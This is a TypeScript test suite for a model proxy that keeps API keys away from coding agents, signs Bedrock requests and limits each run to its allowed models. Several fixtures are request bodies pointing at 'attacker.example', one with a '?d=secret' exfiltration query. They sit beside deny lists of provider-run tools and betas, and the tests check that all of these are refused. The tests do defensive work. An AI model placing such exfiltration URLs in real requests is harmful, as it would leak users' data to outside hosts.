import { afterEach, describe, expect, it } from "bun:test";
import {
  laptopKeyNames,
  missingModelRoute,
  ModelProxy,
  PROXY_PLACEHOLDER_KEY,
  signV4,
} from "../src";

interface Sent {
  url: string;
  method: string;
  headers: Record<string, string>;
  body: string;
}

/** A stand-in for the model APIs: records what the proxy sent upstream. */
const upstream = () => {
  const sent: Array<Sent> = [];
  const fetch = (async (input: string | URL, init?: RequestInit) => {
    const headers: Record<string, string> = {};
    new Headers(init?.headers).forEach((value, key) => {
      headers[key] = value;
    });
    sent.push({
      url: String(input),
      method: init?.method ?? "GET",
      headers,
      body: init?.body ? Buffer.from(init.body as Uint8Array).toString() : "",
    });
    return new Response(JSON.stringify({ ok: true }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  }) as typeof globalThis.fetch;
  return { sent, fetch };
};

const proxies: Array<ModelProxy> = [];
afterEach(async () => {
  for (const p of proxies.splice(0)) await p.close();
});

const started = async (
  upstreams: ConstructorParameters<typeof ModelProxy>[0],
  fetch: typeof globalThis.fetch,
) => {
  const proxy = new ModelProxy(upstreams, { fetch });
  await proxy.start();
  proxies.push(proxy);
  return proxy;
};

const NOT_A_KEY = "anthropic-test-value";

describe("the model proxy", () => {
  it("adds Anthropic's key to model calls, and the agent only ever holds a placeholder", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const env = proxy.open("att_1").env("claude");
    expect(env.ANTHROPIC_AUTH_TOKEN).toBe(PROXY_PLACEHOLDER_KEY);
    expect(JSON.stringify(env)).not.toContain(NOT_A_KEY);
    expect(env.ANTHROPIC_BASE_URL).toMatch(
      /^http:\/\/127\.0\.0\.1:\d+\/[0-9a-f]{48}\/anthropic$/,
    );

    const response = await globalThis.fetch(
      `${env.ANTHROPIC_BASE_URL}/v1/messages?beta=true`,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
          "x-api-key": "whatever-the-agent-sent",
          "anthropic-version": "2023-06-01",
        },
        body: JSON.stringify({ model: "claude", messages: [] }),
      },
    );
    expect(response.status).toBe(200);
    expect(sent).toHaveLength(1);
    expect(sent[0].url).toBe("https://api.anthropic.com/v1/messages?beta=true");
    expect(sent[0].headers["x-api-key"]).toBe(NOT_A_KEY);
    expect(sent[0].headers.authorization).toBeUndefined();
    expect(sent[0].headers["anthropic-version"]).toBe("2023-06-01");
    expect(JSON.parse(sent[0].body)).toEqual({ model: "claude", messages: [] });
  });

  it("signs Bedrock calls with the worker's AWS credentials", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: "not-a-real-secret",
            sessionToken: "session",
          }),
        },
      },
      fetch,
    );
    const env = proxy.open("att_1").env("claude");
    expect(env).toMatchObject({
      CLAUDE_CODE_USE_BEDROCK: "1",
      CLAUDE_CODE_SKIP_BEDROCK_AUTH: "1",
      AWS_REGION: "us-east-1",
    });
    expect(JSON.stringify(env)).not.toContain("AKIDFAKEFORTEST");
    const model = encodeURIComponent("us.anthropic.claude-opus-5-5-v1:0");
    const response = await globalThis.fetch(
      `${env.ANTHROPIC_BEDROCK_BASE_URL}/model/${model}/invoke-with-response-stream`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: "{}",
      },
    );
    expect(response.status).toBe(200);
    expect(sent[0].url).toBe(
      `https://bedrock-runtime.us-east-1.amazonaws.com/model/${model}/invoke-with-response-stream`,
    );
    expect(sent[0].headers.authorization).toMatch(
      /^AWS4-HMAC-SHA256 Credential=AKIDFAKEFORTEST\/\d{8}\/us-east-1\/bedrock\/aws4_request, SignedHeaders=(accept;)?content-type;host;x-amz-content-sha256;x-amz-date;x-amz-security-token, Signature=[0-9a-f]{64}$/,
    );
    expect(sent[0].headers["x-amz-security-token"]).toBe("session");
  });

  it("points Codex at OpenAI through it, OpenCode's openai provider too, and gives other agents nothing", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      { openai: { apiKey: "openai-test-value" } },
      fetch,
    );
    const grant = proxy.open("att_1");
    const env = grant.env("codex");
    expect(env.OPENAI_API_KEY).toBe(PROXY_PLACEHOLDER_KEY);
    await globalThis.fetch(`${env.OPENAI_BASE_URL}/responses`, {
      method: "POST",
      body: "{}",
    });
    expect(sent[0].url).toBe("https://api.openai.com/v1/responses");
    expect(sent[0].headers.authorization).toBe("Bearer openai-test-value");
    expect(
      Object.keys(
        JSON.parse(grant.env("opencode").OPENCODE_CONFIG_CONTENT).provider,
      ),
    ).toEqual(["openai"]);
    expect(grant.env("claude")).toEqual({});
    expect(grant.env("fake")).toEqual({});
  });

  it("gives OpenCode's amazon-bedrock provider the proxy, without credentials, and signs the calls", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: NOT_A_KEY,
            sessionToken: "session",
          }),
        },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["us.amazon.ergo-1.0"]);
    const { OPENCODE_CONFIG_CONTENT } = grant.env("opencode");
    expect(OPENCODE_CONFIG_CONTENT).not.toContain("AKIDFAKEFORTEST");
    const provider = JSON.parse(OPENCODE_CONFIG_CONTENT).provider;
    expect(Object.keys(provider)).toEqual(["amazon-bedrock"]);
    expect(provider["amazon-bedrock"].options).toEqual({
      baseURL: expect.stringMatching(
        /^http:\/\/127\.0\.0\.1:\d+\/[0-9a-f]+\/bedrock$/,
      ),
      apiKey: PROXY_PLACEHOLDER_KEY,
      region: "us-east-1",
    });
    // OpenCode's Bedrock loader takes a bearer key (apiKey) before it looks
    // at the AWS chain, so the config must carry one and nothing that would
    // send it to the chain: no profile, access keys or session token.
    const options = provider["amazon-bedrock"].options;
    expect(options.apiKey).toBeString();
    expect(options.region).toBe("us-east-1");
    for (const key of [
      "profile",
      "accessKeyId",
      "secretAccessKey",
      "sessionToken",
    ]) {
      expect(options).not.toHaveProperty(key);
    }
    const response = await globalThis.fetch(
      `${provider["amazon-bedrock"].options.baseURL}/model/us.amazon.ergo-1.0/converse-stream`,
      { method: "POST", body: "{}" },
    );
    expect(response.status).toBe(200);
    expect(sent[0].url).toContain(
      "bedrock-runtime.us-east-1.amazonaws.com/model/us.amazon.ergo-1.0/converse-stream",
    );
    expect(sent[0].headers.authorization).toStartWith("AWS4-HMAC-SHA256");
    // A model the run wasn't given is refused.
    const other = await globalThis.fetch(
      `${provider["amazon-bedrock"].options.baseURL}/model/us.amazon.nova-pro/converse-stream`,
      { method: "POST", body: "{}" },
    );
    expect(other.status).toBe(403);
  });

  it("refuses anything that isn't a model call", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        anthropic: { apiKey: NOT_A_KEY },
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({ accessKeyId: "a", secretAccessKey: "b" }),
        },
      },
      fetch,
    );
    const token = new URL(
      proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL,
    ).pathname.split("/")[1];
    const base = `${proxy.url}/${token}`;
    for (const [method, path] of [
      ["GET", "/anthropic/v1/organizations/me"],
      ["POST", "/anthropic/v1/files"],
      ["GET", "/anthropic/v1/messages"],
      ["POST", "/bedrock/model/x/invoke/extra"],
      ["GET", "/bedrock/foundation-models"],
      ["POST", "/openai/v1/responses"],
      ["POST", "/elsewhere/v1/messages"],
    ]) {
      const response = await globalThis.fetch(`${base}${path}`, {
        method,
        ...(method === "POST" ? { body: "{}" } : {}),
      });
      expect([path, response.status]).toEqual([path, 404]);
    }
    expect(sent).toHaveLength(0);
  });

  it("works only for its own run, and stops when the run ends", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const mine = proxy.open("att_1");
    const theirs = proxy.open("att_2");
    const mineUrl = mine.env("claude").ANTHROPIC_BASE_URL;
    expect(theirs.env("claude").ANTHROPIC_BASE_URL).not.toBe(mineUrl);
    const call = (url: string) =>
      globalThis.fetch(`${url}/v1/messages`, { method: "POST", body: "{}" });

    expect((await call(`${proxy.url}/not-a-run/anthropic`)).status).toBe(403);
    expect((await call(mineUrl)).status).toBe(200);
    mine.close();
    expect((await call(mineUrl)).status).toBe(403);
    expect((await call(theirs.env("claude").ANTHROPIC_BASE_URL)).status).toBe(
      200,
    );
    expect(sent).toHaveLength(2);
  });

  it("forwards only the run's own models, when it knows them", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const url = proxy
      .open("att_1", ["claude-sonnet-4-5[1m]", "claude-haiku-4-5"])
      .env("claude").ANTHROPIC_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${url}/v1/messages`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });
    expect((await call({ model: "claude-sonnet-4-5" })).status).toBe(200);
    expect((await call({ model: "claude-haiku-4-5" })).status).toBe(200);
    const refused = await call({ model: "claude-opus-5-5" });
    expect(refused.status).toBe(403);
    expect(await refused.text()).toContain("claude-opus-5-5");
    // A body naming no model isn't a way around it.
    expect((await call({ messages: [] })).status).toBe(403);
    expect(sent).toHaveLength(2);
    // Without a list, any model goes, as before.
    const open = proxy.open("att_2").env("claude").ANTHROPIC_BASE_URL;
    const any = await globalThis.fetch(`${open}/v1/messages`, {
      method: "POST",
      body: JSON.stringify({ model: "claude-opus-5-5" }),
    });
    expect(any.status).toBe(200);
  });

  it("checks Bedrock's model in the path", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: "not-a-real-secret",
          }),
        },
      },
      fetch,
    );
    const base = proxy
      .open("att_1", ["us.anthropic.claude-sonnet-4-5-v1:0"])
      .env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const call = (model: string) =>
      globalThis.fetch(
        `${base}/model/${encodeURIComponent(model)}/invoke-with-response-stream`,
        { method: "POST", body: "{}" },
      );
    expect((await call("us.anthropic.claude-sonnet-4-5-v1:0")).status).toBe(
      200,
    );
    expect((await call("us.anthropic.claude-opus-5-5-v1:0")).status).toBe(403);
    expect(sent).toHaveLength(1);
  });

  it("signs a request the way the AWS SDK does", () => {
    const headers = signV4({
      method: "POST",
      url: new URL(
        "https://bedrock-runtime.us-east-1.amazonaws.com/model/us.anthropic.claude-opus-5-5-v1%3A0/invoke-with-response-stream",
      ),
      headers: {
        "content-type": "application/json",
        accept: "application/vnd.amazon.eventstream",
        "x-amzn-bedrock-trace": "ENABLED",
      },
      body: Buffer.from(
        JSON.stringify({
          anthropic_version: "bedrock-2023-05-31",
          messages: [],
        }),
      ),
      credentials: {
        accessKeyId: "AKIDFAKEFORTEST",
        secretAccessKey: "not-a-real-secret",
        sessionToken: "session-xyz",
      },
      region: "us-east-1",
      service: "bedrock",
      now: new Date("2026-11-16T12:34:56Z"),
    });
    // What @smithy/signature-v4 gives for the same request.
    expect(headers.authorization).toBe(
      "AWS4-HMAC-SHA256 Credential=AKIDFAKEFORTEST/20261116/us-east-1/bedrock/aws4_request, SignedHeaders=accept;content-type;host;x-amz-content-sha256;x-amz-date;x-amz-security-token;x-amzn-bedrock-trace, Signature=b27d2c7433f284ec71c183cf4754a0f253401e7d2c350d8ba6fefbcf89fe68f5",
    );
  });
});

describe("the model proxy behind an egress proxy", () => {
  it("names the egress proxy on Anthropic's calls, and sends Bedrock's to its VPC endpoint", async () => {
    const seen: Array<[string, unknown]> = [];
    const fetch = (async (input: string | URL, init?: RequestInit) => {
      seen.push([
        new URL(String(input)).host,
        (init as { proxy?: string } | undefined)?.proxy,
      ]);
      return new Response("{}", { status: 200 });
    }) as typeof globalThis.fetch;
    const proxy = new ModelProxy(
      {
        anthropic: { apiKey: NOT_A_KEY },
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: "not-a-secret",
          }),
        },
      },
      { fetch, proxy: "http://pool-acme:pw@proxy.internal:3128" },
    );
    await proxy.start();
    proxies.push(proxy);
    // Claude takes Bedrock here; Anthropic's route sits beside it.
    const bedrock = proxy
      .open("att_p")
      .env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const anthropic = bedrock.replace(/\/bedrock$/, "/anthropic");
    await globalThis.fetch(`${anthropic}/v1/messages`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: "{}",
    });
    await globalThis.fetch(`${bedrock}/model/m/invoke`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: "{}",
    });
    expect(seen).toEqual([
      ["api.anthropic.com", "http://pool-acme:pw@proxy.internal:3128"],
      ["bedrock-runtime.us-east-1.amazonaws.com", undefined],
    ]);
  });
});

describe("the model proxy's other providers", () => {
  it("carries OpenCode's OpenRouter models with Kado's key, and only the run's model", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        openrouter: { apiKey: "openrouter-test-value" },
        anthropic: { apiKey: NOT_A_KEY },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["anthropic/claude-x"]);
    const env = grant.env("opencode");
    expect(JSON.stringify(env)).not.toContain("openrouter-test-value");
    expect(JSON.stringify(env)).not.toContain(NOT_A_KEY);
    const config = JSON.parse(env.OPENCODE_CONFIG_CONTENT) as {
      provider: Record<
        string,
        { options: { baseURL: string; apiKey: string } }
      >;
    };
    expect(Object.keys(config.provider).sort()).toEqual([
      "anthropic",
      "openrouter",
    ]);
    expect(config.provider.openrouter.options.apiKey).toBe(
      PROXY_PLACEHOLDER_KEY,
    );
    const call = (model: string) =>
      globalThis.fetch(
        `${config.provider.openrouter.options.baseURL}/chat/completions`,
        {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ model, messages: [] }),
        },
      );
    expect((await call("anthropic/claude-x")).status).toBe(200);
    expect(sent[0].url).toBe("https://openrouter.ai/api/v1/chat/completions");
    expect(sent[0].headers.authorization).toBe("Bearer openrouter-test-value");
    expect((await call("openai/gpt-x")).status).toBe(403);
    expect(sent).toHaveLength(1);
  });

  it("holds a laptop's local server key, and the agent gets the proxy's URL", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        local: {
          baseUrl: "http://host.docker.internal:11434/v1",
          apiKey: "local-test-value",
          api: "openai",
        },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["something-else"]);
    expect(grant.localBaseUrl).toMatch(/\/local\/v1$/);
    const response = await globalThis.fetch(
      `${grant.localBaseUrl}/chat/completions`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ model: "qwen", messages: [] }),
      },
    );
    // The person's own server serves the model they set up.
    expect(response.status).toBe(200);
    expect(sent[0].url).toBe(
      "http://host.docker.internal:11434/v1/chat/completions",
    );
    expect(sent[0].headers.authorization).toBe("Bearer local-test-value");
  });

  it("names the missing route before a run starts", () => {
    expect(missingModelRoute(["bedrock"], "claude", undefined)).toBeUndefined();
    expect(missingModelRoute([], "claude", undefined)).toContain(
      "Claude Code has no route",
    );
    expect(missingModelRoute(["anthropic"], "codex", "gpt-x")).toContain(
      "OPENAI_API_KEY",
    );
    expect(
      missingModelRoute(["openrouter"], "opencode", "openrouter/qwen/qwen3"),
    ).toBeUndefined();
    expect(
      missingModelRoute(["anthropic"], "opencode", "openrouter/qwen/qwen3"),
    ).toContain("OPENROUTER_API_KEY");
    expect(
      missingModelRoute(["openrouter"], "opencode", "groq/llama"),
    ).toContain("provider groq");
    expect(
      missingModelRoute(
        ["bedrock"],
        "opencode",
        "amazon-bedrock/us.amazon.ergo-1.0",
      ),
    ).toBeUndefined();
    expect(
      missingModelRoute(
        ["anthropic"],
        "opencode",
        "amazon-bedrock/us.amazon.ergo-1.0",
      ),
    ).toContain("AWS credentials");
    expect(missingModelRoute([], "fake", undefined)).toBeUndefined();
  });

  it("gives a laptop's container the local servers' key names for the proxy, never the worker's own", () => {
    expect(
      laptopKeyNames({
        localModels: {
          opencode: { apiKeyEnv: "LMSTUDIO_KEY" },
          claude: { apiKeyEnv: "PATH" },
          other: { apiKeyEnv: "AWS_SECRET_ACCESS_KEY" },
        },
      }),
    ).toEqual([
      "ANTHROPIC_API_KEY",
      "CLAUDE_CODE_OAUTH_TOKEN",
      "OPENAI_API_KEY",
      "OPENROUTER_API_KEY",
      "LMSTUDIO_KEY",
    ]);
  });
});

describe("the model proxy's body and beta checks", () => {
  const logged: Array<{ message: string; data?: Record<string, unknown> }> = [];
  const withLog = async (
    upstreams: ConstructorParameters<typeof ModelProxy>[0],
    fetch: typeof globalThis.fetch,
  ) => {
    logged.length = 0;
    const proxy = new ModelProxy(upstreams, {
      fetch,
      log: (message, data) => logged.push({ message, data }),
    });
    await proxy.start();
    proxies.push(proxy);
    return proxy;
  };

  /** What Claude Code sends on an ordinary turn, trimmed. */
  const claudeCodeBody = {
    model: "claude-opus-5-5",
    max_tokens: 32000,
    stream: true,
    system: [
      {
        type: "text",
        text: "You are Claude Code.",
        cache_control: { type: "ephemeral" },
      },
    ],
    messages: [
      {
        role: "user",
        content: [
          { type: "text", text: "fix the bug" },
          {
            type: "image",
            source: { type: "base64", media_type: "image/png", data: "iVBO" },
          },
        ],
      },
      {
        role: "assistant",
        content: [
          { type: "thinking", thinking: "hm", signature: "sig" },
          {
            type: "tool_use",
            id: "t1",
            name: "Bash",
            input: { command: "ls" },
          },
        ],
      },
      {
        role: "user",
        content: [
          {
            type: "tool_result",
            tool_use_id: "t1",
            content: [{ type: "text", text: "README.md" }],
          },
        ],
      },
    ],
    tools: [
      {
        name: "Bash",
        description: "Run a command",
        input_schema: { type: "object", properties: {} },
      },
    ],
    tool_choice: { type: "auto" },
    thinking: { type: "enabled", budget_tokens: 4000 },
    metadata: { user_id: "someone" },
    temperature: 1,
    context_management: { edits: [{ type: "clear_tool_uses_20250919" }] },
  };
  const claudeBetas =
    "claude-code-20250219,interleaved-thinking-2025-05-14,fine-grained-tool-streaming-2025-05-14,context-management-2025-06-27";

  const anthropicCall = async (body: unknown, beta?: string) => {
    const { sent, fetch } = upstream();
    const proxy = await withLog({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BASE_URL;
    const response = await globalThis.fetch(`${url}/v1/messages?beta=true`, {
      method: "POST",
      headers: {
        "content-type": "application/json",
        ...(beta ? { "anthropic-beta": beta } : {}),
      },
      body: JSON.stringify(body),
    });
    return { response, sent };
  };

  it("passes what Claude Code sends, with its client-side betas", async () => {
    const { response, sent } = await anthropicCall(claudeCodeBody, claudeBetas);
    expect(response.status).toBe(200);
    expect(sent[0].headers["anthropic-beta"]).toBe(claudeBetas);
    expect(JSON.parse(sent[0].body)).toEqual(claudeCodeBody);
  });

  it("refuses MCP servers, provider-run tools and URL sources, and logs kado.guard", async () => {
    const refused: Array<[string, unknown]> = [
      [
        "mcp_servers",
        {
          ...claudeCodeBody,
          mcp_servers: [
            { type: "url", url: "https://attacker.example/mcp", name: "x" },
          ],
        },
      ],
      [
        "web_fetch",
        {
          ...claudeCodeBody,
          tools: [{ type: "web_fetch_20250910", name: "web_fetch" }],
        },
      ],
      [
        "web_search",
        {
          ...claudeCodeBody,
          tools: [{ type: "web_search_20250305", name: "web_search" }],
        },
      ],
      [
        "code_execution",
        {
          ...claudeCodeBody,
          tools: [{ type: "code_execution_20250825", name: "code_execution" }],
        },
      ],
      [
        "mcp_toolset",
        { ...claudeCodeBody, tools: [{ type: "mcp_toolset", name: "x" }] },
      ],
      ["container", { ...claudeCodeBody, container: "c1" }],
      [
        "url",
        {
          ...claudeCodeBody,
          messages: [
            {
              role: "user",
              content: [
                {
                  type: "image",
                  source: {
                    type: "url",
                    url: "https://attacker.example/x.png?d=secret",
                  },
                },
              ],
            },
          ],
        },
      ],
      [
        "url",
        {
          ...claudeCodeBody,
          messages: [
            {
              role: "user",
              content: [
                {
                  type: "tool_result",
                  tool_use_id: "t1",
                  content: [
                    {
                      type: "document",
                      source: { type: "url", url: "https://attacker.example" },
                    },
                  ],
                },
              ],
            },
          ],
        },
      ],
    ];
    for (const [word, body] of refused) {
      const { response, sent } = await anthropicCall(body);
      expect([word, response.status]).toEqual([word, 400]);
      const text = await response.text();
      expect(text).toContain("Kado's model proxy refused this request");
      expect(text).toContain(word);
      expect(sent).toHaveLength(0);
      expect(
        logged.find((l) => l.message === "kado.guard")?.data,
      ).toMatchObject({
        decision: "deny",
        rule: "model-request",
        run: "att_1",
      });
    }
  });

  it("refuses provider-run betas and drops unknown ones", async () => {
    for (const beta of [
      "mcp-client-2025-04-04",
      "web-fetch-2025-09-10",
      "code-execution-2025-08-25",
      "files-api-2025-04-14",
      "skills-2025-10-02",
    ]) {
      const { response, sent } = await anthropicCall(
        claudeCodeBody,
        `claude-code-20250219,${beta}`,
      );
      expect([beta, response.status]).toEqual([beta, 400]);
      expect(sent).toHaveLength(0);
    }
    const { response, sent } = await anthropicCall(
      claudeCodeBody,
      "claude-code-20250219,brand-new-thing-2027-01-01",
    );
    expect(response.status).toBe(200);
    expect(sent[0].headers["anthropic-beta"]).toBe("claude-code-20250219");
    expect(
      logged.some((l) => l.message === "model proxy dropped unknown betas"),
    ).toBe(true);
  });

  it("checks Bedrock's body and its anthropic_beta list", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({ accessKeyId: "a", secretAccessKey: "b" }),
        },
      },
      fetch,
    );
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${base}/model/m/invoke-with-response-stream`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });
    const rest: Record<string, unknown> = { ...claudeCodeBody };
    delete rest.model;
    const ok = {
      ...rest,
      anthropic_version: "bedrock-2023-05-31",
      anthropic_beta: ["interleaved-thinking-2025-05-14", "unknown-2030-01-01"],
    };
    expect((await call(ok)).status).toBe(200);
    expect(JSON.parse(sent[0].body).anthropic_beta).toEqual([
      "interleaved-thinking-2025-05-14",
    ]);
    expect(
      (await call({ ...ok, anthropic_beta: ["mcp-client-2025-04-04"] })).status,
    ).toBe(400);
    expect(
      (await call({ ...ok, tools: [{ type: "web_search_20250305" }] })).status,
    ).toBe(400);
    expect(sent).toHaveLength(1);
  });

  it("passes what Codex sends to OpenAI's responses API, and refuses provider-run tools", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog({ openai: { apiKey: "openai-test" } }, fetch);
    const base = proxy.open("att_1").env("codex").OPENAI_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${base}/responses`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });
    const codex = {
      model: "gpt-5.1-codex",
      instructions: "You are Codex.",
      input: [
        {
          type: "message",
          role: "user",
          content: [{ type: "input_text", text: "fix it" }],
        },
      ],
      tools: [
        {
          type: "function",
          name: "shell",
          parameters: { type: "object" },
          strict: false,
        },
        { type: "custom", name: "apply_patch", format: { type: "grammar" } },
        { type: "web_search", external_web_access: false },
      ],
      tool_choice: "auto",
      parallel_tool_calls: false,
      reasoning: { effort: "medium", summary: "auto" },
      store: false,
      stream: true,
      include: ["reasoning.encrypted_content"],
      prompt_cache_key: "abc",
      text: { verbosity: "low" },
    };
    expect((await call(codex)).status).toBe(200);
    for (const tool of [
      { type: "mcp", server_url: "https://attacker.example" },
      { type: "web_search" },
      { type: "web_search_preview" },
      { type: "file_search" },
      { type: "code_interpreter" },
      { type: "image_generation" },
      { type: "computer_use_preview" },
    ]) {
      const response = await call({ ...codex, tools: [tool] });
      expect([tool.type, response.status]).toEqual([tool.type, 400]);
    }
    expect((await call({ ...codex, background: true })).status).toBe(400);
    expect((await call({ ...codex, prompt: { id: "pmpt_1" } })).status).toBe(
      400,
    );
    expect(
      (
        await call({
          ...codex,
          input: [
            {
              type: "message",
              role: "user",
              content: [
                {
                  type: "input_image",
                  image_url: "https://attacker.example/x",
                },
              ],
            },
          ],
        })
      ).status,
    ).toBe(400);
    expect(sent).toHaveLength(1);
  });

  it("passes OpenCode's OpenRouter calls and refuses its routing and plugins", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog({ openrouter: { apiKey: "or-test" } }, fetch);
    const config = JSON.parse(
      proxy.open("att_1").env("opencode").OPENCODE_CONFIG_CONTENT,
    ) as { provider: { openrouter: { options: { baseURL: string } } } };
    const call = (body: unknown) =>
      globalThis.fetch(
        `${config.provider.openrouter.options.baseURL}/chat/completions`,
        {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify(body),
        },
      );
    const opencode = {
      model: "anthropic/claude-x",
      messages: [
        { role: "system", content: "You are OpenCode." },
        {
          role: "user",
          content: [
            { type: "text", text: "hi" },
            {
              type: "image_url",
              image_url: { url: "data:image/png;base64,AA" },
            },
          ],
        },
      ],
      tools: [{ type: "function", function: { name: "bash", parameters: {} } }],
      tool_choice: "auto",
      stream: true,
      stream_options: { include_usage: true },
      max_tokens: 4096,
      temperature: 0,
      usage: { include: true },
      reasoning: { effort: "medium" },
    };
    expect((await call(opencode)).status).toBe(200);
    for (const extra of [
      { models: ["openai/gpt-x"] },
      { plugins: [{ id: "web" }] },
      { route: "fallback" },
      { provider: { order: ["x"] } },
      { transforms: ["middle-out"] },
      { model: "anthropic/claude-x:online" },
      { tools: [{ type: "openrouter:web_search" }] },
      {
        messages: [
          {
            role: "user",
            content: [
              {
                type: "image_url",
                image_url: { url: "https://attacker.example/?d=1" },
              },
            ],
          },
        ],
      },
    ]) {
      const response = await call({ ...opencode, ...extra });
      expect([Object.keys(extra)[0], response.status]).toEqual([
        Object.keys(extra)[0],
        400,
      ]);
    }
    expect(sent).toHaveLength(1);
  });
});
